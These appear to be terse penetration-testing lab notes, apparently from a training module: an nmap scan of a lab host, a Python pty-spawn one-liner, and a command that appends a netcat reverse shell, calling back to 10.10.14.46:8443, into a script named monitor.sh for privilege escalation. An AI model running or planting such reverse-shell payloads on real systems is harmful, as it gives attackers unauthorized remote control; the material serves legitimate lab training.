```shell
└─$ nmap -sV -Pn --open 10.129.155.140
Starting Nmap 7.95 ( https://nmap.org ) at 2025-07-22 15:02 EAT
Nmap scan report for 10.129.155.140
Host is up (0.14s latency).
Not shown: 833 closed tcp ports (reset), 165 filtered tcp ports (no-response)
Some closed ports may be reported as filtered due to --defeat-rst-ratelimit
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 7.2p2 Ubuntu 4ubuntu2.2 (Ubuntu Linux; protocol 2.0)
80/tcp open  http    Apache httpd 2.4.18 ((Ubuntu))
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```


**one-liner to spawn a pseudo-terminal so commands such as `su` and `sudo` work as discussed previously in this Module.**

```shell
python3 -c 'import pty; pty.spawn("/bin/bash")'
```


```bash
echo 'rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc 10.10.14.46 8443 >/tmp/f' | tee -a monitor.sh
```

